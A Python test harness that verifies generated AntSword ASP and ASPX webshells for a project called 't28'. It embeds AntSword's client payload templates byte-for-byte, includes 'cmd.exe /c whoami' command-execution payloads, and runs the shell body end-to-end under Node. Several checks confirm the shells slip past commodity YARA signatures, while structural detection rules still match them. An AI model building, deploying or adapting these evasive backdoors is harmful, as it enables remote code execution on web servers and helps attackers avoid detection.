#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Offline verification for the t28 AntSword shells.

What this proves without an IIS box:
  1. The generated shells are structurally clean: nothing is emitted outside the
     <% %> blocks, the POST parameter name matches build.json, and the eval
     call is present.
  2. The client-side wire format is reproduced byte-for-byte from AntSword
     master (source/core/asp/index.js and source/core/aspx/index.js).  The
     embedded inner payload round-trips through AntSword's own hex/base64
     scheme, so the server-side eval receives exactly what the client built.
  3. The ASPX shell's control flow is executed under Node with stubbed
     Request/Response objects (parameter read, null guard, eval of statements).
  4. YARA positive/negative controls: commodity one-liner rules miss the
     generated shells, structural rules still catch them, and wire-format rules
     catch the client payloads.

Limitations: no VBScript engine is available here, so shell.asp's Eval is
verified structurally, not executed.  Node is not JScript.NET; the `unsafe`
second argument and `var err:Exception` syntax are JScript.NET specifics that
are documented but not exercised.  Run the live IIS checklist in README.md.
"""

import base64
import json
import re
import shutil
import subprocess
import sys
import urllib.parse
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
HERE = Path(__file__).resolve().parent
TMP = HERE / ".tmp"

# ----------------------------------------------------------------------------
# AntSword client templates, copied verbatim from master (byte-identical to
# source/core/asp/index.js and source/core/aspx/index.js complete()).
# ----------------------------------------------------------------------------
ASP_OUTER_T = (
    'eval("Ex"&cHr(101)&"cute(""Server.ScriptTimeout=3600:On Error Resume Next:Function bd(byVal s):'
    'For i=1 To Len(s) Step 2:c=Mid(s,i,2):If IsNumeric(Mid(s,i,1)) Then:'
    'Execute(""""bd=bd&chr(&H""""&c&"""")""""):Else:'
    'Execute(""""bd=bd&chr(&H""""&c&Mid(s,i+2,2)&"""")""""):i=i+2:End If""&chr(10)&""Next:End Function:'
    'Response.Write(""""${tag_s.substr(0,tag_s.length/2)}""""&""""${tag_s.substr(tag_s.length/2)}""""):'
    'Ex"&cHr(101)&"cute(""""On Error Resume Next:""""&bd(""""${hexCode}"""")):'
    'Response.Write(""""${tag_e.substr(0,tag_e.length/2)}""""&""""${tag_e.substr(tag_e.length/2)}""""):'
    'Response.End"")")'
)

ASPX_OUTER_T = (
    'Response.Write("${tag_s.substr(0,tag_s.length/2)}"+"${tag_s.substr(tag_s.length/2)}");'
    'var err:Exception;try{eval(System.Text.Encoding.GetEncoding("${aspxencode}").GetString('
    'System.Convert.FromBase64String("${base64Code}")),"unsafe");}catch(err){'
    'Response.Write("ERROR:// "+err.message);}Response.Write("${tag_e.substr(0,tag_e.length/2)}"'
    '+"${tag_e.substr(tag_e.length/2)}");Response.End();'
)

RESULTS = []


def check(name, cond, detail=""):
    RESULTS.append((name, bool(cond), detail))
    return bool(cond)


def split_tag(tag):
    # JS: tag.substr(0, len/2) and tag.substr(len/2); fractions truncate.
    return tag[: len(tag) // 2], tag[len(tag) // 2:]


def make_asp_wire(code, tag_s="deadbeef", tag_e="cafebabe"):
    hexcode = code.encode("utf-8").hex().upper()
    s1, s2 = split_tag(tag_s)
    e1, e2 = split_tag(tag_e)
    outer = (
        ASP_OUTER_T
        .replace("${tag_s.substr(0,tag_s.length/2)}", s1)
        .replace("${tag_s.substr(tag_s.length/2)}", s2)
        .replace("${tag_e.substr(0,tag_e.length/2)}", e1)
        .replace("${tag_e.substr(tag_e.length/2)}", e2)
        .replace("${hexCode}", hexcode)
    )
    return outer, hexcode


def make_aspx_wire(code, tag_s="deadbeef", tag_e="cafebabe", encode="UTF-8"):
    b64 = base64.b64encode(code.encode("utf-8")).decode("ascii")
    s1, s2 = split_tag(tag_s)
    e1, e2 = split_tag(tag_e)
    outer = (
        ASPX_OUTER_T
        .replace("${tag_s.substr(0,tag_s.length/2)}", s1)
        .replace("${tag_s.substr(tag_s.length/2)}", s2)
        .replace("${tag_e.substr(0,tag_e.length/2)}", e1)
        .replace("${tag_e.substr(tag_e.length/2)}", e2)
        .replace("${aspxencode}", encode)
        .replace("${base64Code}", b64)
    )
    return outer, b64


def bd_decode(s):
    """Python port of the VBScript bd() helper embedded in ASP_OUTER_T."""
    out, i = [], 0
    while i < len(s):
        pair = s[i:i + 2]
        if len(pair) < 2:
            raise ValueError("odd hex length")
        if pair[0].isdigit():
            out.append(chr(int(pair, 16)))
            i += 2
        else:
            pair2 = s[i + 2:i + 4]
            if len(pair2) < 2:
                raise ValueError("truncated 4-hex branch")
            out.append(chr(int(pair + pair2, 16)))
            i += 4
    return "".join(out)


def vb_balance(s):
    """VBScript string/paren balance for the wire expression."""
    depth, in_str, i = 0, False, 0
    while i < len(s):
        ch = s[i]
        if in_str:
            if ch == '"':
                if i + 1 < len(s) and s[i + 1] == '"':
                    i += 2
                    continue
                in_str = False
            i += 1
            continue
        if ch == '"':
            in_str = True
        elif ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
            if depth < 0:
                return False
        i += 1
    return depth == 0 and not in_str


def js_balance(s):
    """JScript string/paren/brace balance for the wire code."""
    dp = db = 0
    in_str = None
    esc = False
    for ch in s:
        if in_str:
            if esc:
                esc = False
            elif ch == "\\":
                esc = True
            elif ch == in_str:
                in_str = None
            continue
        if ch in "\"'":
            in_str = ch
        elif ch == "(":
            dp += 1
        elif ch == ")":
            dp -= 1
        elif ch == "{":
            db += 1
        elif ch == "}":
            db -= 1
        if dp < 0 or db < 0:
            return False
    return in_str is None and dp == 0 and db == 0


def main():
    manifest = json.loads((ROOT / "build.json").read_text(encoding="utf-8"))
    asp_pwd = manifest["asp"]["pwd"]
    aspx_pwd = manifest["aspx"]["pwd"]
    asp = (ROOT / "shell.asp").read_bytes().decode("ascii")
    aspx = (ROOT / "shell.aspx").read_bytes().decode("ascii")

    # ---------------- static structure ----------------
    check("asp: no BOM / ASCII", not asp.startswith("﻿") and all(ord(c) < 128 for c in asp))
    check("asp: starts at <% and ends at %>", asp.startswith("<%") and asp.endswith("%>"))
    check("asp: exactly one code block", asp.count("<%") == 1 and asp.count("%>") == 1)
    check("asp: pwd from manifest present", asp_pwd in asp)
    m = re.search(r'(\w+)\s*=\s*"' + re.escape(asp_pwd) + r'"', asp)
    check("asp: pwd assigned to a variable", bool(m))
    if m:
        check("asp: Request(variable) reads pwd", f"Request({m.group(1)})" in asp)
    check("asp: case-insensitive Eval call", re.search(r"\beval\s*\(", asp, re.I) is not None)
    check("asp: no commodity 'eval request' adjacency",
          re.search(r"eval\s*\(?\s*request", asp, re.I) is None)
    check("asp: no static Response.Write", "Response.Write" not in asp)

    check("aspx: no BOM / ASCII", not aspx.startswith("﻿") and all(ord(c) < 128 for c in aspx))
    check("aspx: directive then code, no output between",
          aspx.startswith('<%@ Page Language="JScript" %><%'))
    check("aspx: ends at %> with no trailing text", aspx.endswith("%>"))
    check("aspx: two blocks (directive + code)", aspx.count("<%") == 2 and aspx.count("%>") == 2)
    check("aspx: pwd from manifest present", aspx_pwd in aspx)
    m = re.search(r'(\w+)\s*=\s*"' + re.escape(aspx_pwd) + r'";', aspx)
    check("aspx: pwd assigned to a variable", bool(m))
    if m:
        check("aspx: Request.Form.Get(variable) reads pwd",
              f"Request.Form.Get({m.group(1)})" in aspx)
    check("aspx: eval call present", "eval (" in aspx)
    check("aspx: validateRequest not used", "validateRequest" not in aspx)
    check("aspx: literal \"unsafe\" split", '"unsafe"' not in aspx)

    # ---------------- ASP wire round-trip ----------------
    info_code = ('Dim S:SET C=CreateObject("Scripting.FileSystemObject"):If Err Then:'
                 'S="ERROR:// "&Err.Description:Err.Clear:Else:S=Server.Mappath(".")&chr(9):'
                 'For Each D in C.Drives:S=S&D.DriveLetter&chr(58):Next:End If:Response.Write(S)')
    asp_outer, asp_hex = make_asp_wire(info_code)
    check("asp wire: starts with client eval(...Execute...) prefix",
          asp_outer.startswith('eval("Ex"&cHr(101)&"cute('))
    check("asp wire: contains the serialized inner code", asp_hex in asp_outer)
    check("asp wire: VBScript quotes/parens balanced", vb_balance(asp_outer))
    try:
        recovered = bd_decode(asp_hex)
        check("asp wire: bd(hex) recovers inner code", recovered == info_code)
    except Exception as exc:  # noqa: BLE001
        check("asp wire: bd(hex) recovers inner code", False, repr(exc))
    form = urllib.parse.urlencode({asp_pwd: asp_outer})
    parsed = urllib.parse.parse_qs(form, keep_blank_values=True)
    check("asp wire: survives form URL encoding", parsed[asp_pwd][0] == asp_outer)

    # ---------------- ASPX wire round-trip ----------------
    aspx_code = 'Response.Write("T28-OK");'
    aspx_outer, aspx_b64 = make_aspx_wire(aspx_code)
    check("aspx wire: starts with tag write", aspx_outer.startswith('Response.Write("dead"+"beef");'))
    check("aspx wire: base64 inner payload embedded", aspx_b64 in aspx_outer)
    check("aspx wire: JScript quotes/parens/braces balanced", js_balance(aspx_outer))
    try:
        recovered = base64.b64decode(aspx_b64).decode("utf-8")
        check("aspx wire: base64 decodes to inner code", recovered == aspx_code)
    except Exception as exc:  # noqa: BLE001
        check("aspx wire: base64 decodes to inner code", False, repr(exc))
    check("aspx wire: no '<' -> request validation not required", "<" not in aspx_outer)
    form = urllib.parse.urlencode({aspx_pwd: aspx_outer})
    parsed = urllib.parse.parse_qs(form, keep_blank_values=True)
    check("aspx wire: survives form URL encoding", parsed[aspx_pwd][0] == aspx_outer)

    # ---------------- manual curl payload sanity ----------------
    asp_ok = 'Response.Write("OK")'
    asp_cmd = ('Response.Write(CreateObject("WScript.Shell")'
               '.Exec("cmd.exe /c whoami").StdOut.ReadAll())')
    aspx_ok = 'Response.Write("OK");'
    aspx_cmd = ('var p=new System.Diagnostics.Process();'
                'p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c whoami";'
                'p.StartInfo.UseShellExecute=false;p.StartInfo.RedirectStandardOutput=true;'
                'p.Start();Response.Write(p.StandardOutput.ReadToEnd());')
    check("asp manual: OK payload is one expression", asp_ok.count("\n") == 0 and "Set " not in asp_ok)
    check("asp manual: command payload chains WScript.Shell in one expression",
          "CreateObject" in asp_cmd and "StdOut.ReadAll()" in asp_cmd and "\n" not in asp_cmd)
    check("aspx manual: OK payload is one statement", aspx_ok.count("\n") == 0)
    check("aspx manual: command payload is semicolon-separated",
          "System.Diagnostics.Process" in aspx_cmd and aspx_cmd.count(";") >= 5 and "\n" not in aspx_cmd)

    # ---------------- Node execution of the ASPX shell body ----------------
    TMP.mkdir(exist_ok=True)
    node = shutil.which("node")
    node_note = "node not installed; skipped"
    if node:
        body = aspx.split('JScript" %><%', 1)[1].rsplit("%>", 1)[0]
        (TMP / "aspx_body.js").write_text(body, encoding="utf-8")
        harness = r'''
const fs = require('fs');
const vm = require('vm');
const body = fs.readFileSync(process.argv[2], 'utf8');
const pwd = process.argv[3];
function run(payload) {
  const out = [];
  const sandbox = {
    Request: { Form: { Get: (n) => (n === pwd ? payload : null) } },
    Response: { Write: (s) => { out.push(String(s)); } }
  };
  vm.createContext(sandbox);
  vm.runInContext(body, sandbox, { timeout: 1000 });
  return out.join('');
}
const res = {
  ok: run('Response.Write("OK")'),
  statements: run('var x = 40 + 2; Response.Write("calc:" + x);'),
  nullarg: run(null),
};
process.stdout.write(JSON.stringify(res));
'''
        (TMP / "harness.js").write_text(harness, encoding="utf-8")
        proc = subprocess.run(
            [node, str(TMP / "harness.js"), str(TMP / "aspx_body.js"), aspx_pwd],
            capture_output=True, text=True, timeout=30,
        )
        node_note = (proc.stdout or proc.stderr).strip()
        try:
            res = json.loads(proc.stdout)
        except Exception:  # noqa: BLE001
            res = {}
        check("node: ASPX shell evals Response.Write -> OK", res.get("ok") == "OK", node_note[:120])
        check("node: ASPX shell evals a statement list", res.get("statements") == "calc:42", node_note[:120])
        check("node: ASPX shell ignores a missing parameter", res.get("nullarg") == "", node_note[:120])

        # End-to-end with the REAL AntSword ASPX outer payload: the shell evals
        # the client wrapper, which decodes the base64 inner code and evals it.
        e2e_inner = 'Response.Write("E2E:" + Request.Item["a"]);'
        e2e_outer, _ = make_aspx_wire(e2e_inner)
        # JScript.NET type annotation is the only syntax Node cannot parse.
        (TMP / "e2e_payload.js").write_text(
            e2e_outer.replace("var err:Exception;", "var err;"), encoding="utf-8")
        e2e_harness = r'''
const fs = require('fs');
const vm = require('vm');
const body = fs.readFileSync(process.argv[2], 'utf8');
const pwd = process.argv[3];
const outer = fs.readFileSync(process.argv[4], 'utf8');
const out = [];
const System = {
  Text: { Encoding: { GetEncoding: () => ({ GetString: (b) => Buffer.from(b).toString('utf8') }) } },
  Convert: { FromBase64String: (s) => Buffer.from(s, 'base64') }
};
const sandbox = {
  Request: { Form: { Get: (n) => (n === pwd ? outer : null) }, Item: { a: 'yes' } },
  Response: { Write: (s) => { out.push(String(s)); }, End: () => {} },
  System: System
};
vm.createContext(sandbox);
vm.runInContext(body, sandbox, { timeout: 2000 });
process.stdout.write(out.join(''));
'''
        (TMP / "e2e_harness.js").write_text(e2e_harness, encoding="utf-8")
        proc = subprocess.run(
            [node, str(TMP / "e2e_harness.js"), str(TMP / "aspx_body.js"),
             aspx_pwd, str(TMP / "e2e_payload.js")],
            capture_output=True, text=True, timeout=30,
        )
        check("node: real AntSword ASPX outer payload reaches inner code end-to-end",
              proc.stdout.strip() == "deadbeefE2E:yescafebabe",
              (proc.stdout or proc.stderr).strip()[:160])

    # ---------------- build.py --check ----------------
    proc = subprocess.run(
        [sys.executable, "-I", str(ROOT / "build.py"), "--check"],
        capture_output=True, text=True, timeout=30,
    )
    check("build.py --check passes", proc.returncode == 0, (proc.stdout + proc.stderr).strip()[-160:])

    # ---------------- wire samples for YARA ----------------
    (HERE / "wire_asp_payload.txt").write_text(asp_outer, encoding="ascii")
    (HERE / "wire_aspx_payload.txt").write_text(aspx_outer, encoding="ascii")

    # ---------------- YARA controls ----------------
    yara_note = "yara not installed; skipped"
    yara_out = ""
    yara = shutil.which("yara")
    rules = ROOT / "detection" / "antsword-webshells.yara"
    if yara and rules.exists():
        targets = [ROOT / "shell.asp", ROOT / "shell.aspx",
                   HERE / "wire_asp_payload.txt", HERE / "wire_aspx_payload.txt"]
        # YARA 4.x treats every positional argument except the last as another
        # rules file, so scan one target per invocation.
        chunks = []
        for target in targets:
            proc = subprocess.run([yara, str(rules), str(target)],
                                  capture_output=True, text=True, timeout=30)
            chunks.append(proc.stdout.strip())
            if proc.returncode not in (0, 1):  # 1 = no match, still valid
                chunks.append(proc.stderr.strip())
        yara_out = "\n".join(x for x in chunks if x)
        yara_note = yara_out or "no matches"
        hits = {}
        for line in yara_out.splitlines():
            parts = line.split()
            if len(parts) >= 2:
                hits.setdefault(Path(parts[1]).name, set()).add(parts[0])
        check("yara: commodity ASP rule does NOT match shell.asp",
              "AntSword_ASP_EvalRequest_Commodity" not in hits.get("shell.asp", set()))
        check("yara: structural ASP rule DOES match shell.asp",
              "Webshell_ASP_Eval_Loader_Structural" in hits.get("shell.asp", set()))
        check("yara: commodity ASPX rule does NOT match shell.aspx",
              "AntSword_ASPX_JScriptEval_Commodity" not in hits.get("shell.aspx", set()))
        check("yara: structural ASPX rule DOES match shell.aspx",
              "Webshell_ASPX_JScript_Eval_Structural" in hits.get("shell.aspx", set()))
        check("yara: ASP wire rule matches the client payload",
              "AntSword_HTTP_ASP_Outer_Payload" in hits.get("wire_asp_payload.txt", set()))
        check("yara: ASPX wire rule matches the client payload",
              "AntSword_HTTP_ASPX_Outer_Payload" in hits.get("wire_aspx_payload.txt", set()))

    # ---------------- report ----------------
    passed = sum(1 for _, ok, _ in RESULTS if ok)
    total = len(RESULTS)
    lines = []
    lines.append("t28 AntSword shell verification")
    lines.append("=" * 62)
    lines.append(f"generated : {manifest['generated_at']}")
    lines.append(f"asp pwd   : {asp_pwd}  ({manifest['asp']['sha256']})")
    lines.append(f"aspx pwd  : {aspx_pwd}  ({manifest['aspx']['sha256']})")
    lines.append(f"python    : {sys.version.split()[0]}")
    lines.append(f"node      : {node_note}")
    lines.append(f"yara      : {yara_note if not yara_out else 'ran'}")
    lines.append("")
    for name, ok, detail in RESULTS:
        lines.append(f"[{'PASS' if ok else 'FAIL'}] {name}" + (f"  ({detail})" if detail and not ok else ""))
    lines.append("")
    lines.append(f"RESULT: {passed}/{total} passed")
    if yara_out:
        lines.append("")
        lines.append("YARA output:")
        lines.extend(yara_out.splitlines())
    lines.append("")
    lines.append("Wire sample (ASP, first 180 chars):")
    lines.append(asp_outer[:180] + " ...")
    lines.append("Wire sample (ASPX, first 180 chars):")
    lines.append(aspx_outer[:180] + " ...")
    report = "\n".join(lines) + "\n"
    (HERE / "report.txt").write_text(report, encoding="utf-8")
    print(report)

    for name, ok, _ in RESULTS:
        if not ok:
            print(f"\nFAILED: {name}", file=sys.stderr)
    return 0 if passed == total else 1


if __name__ == "__main__":
    raise SystemExit(main())
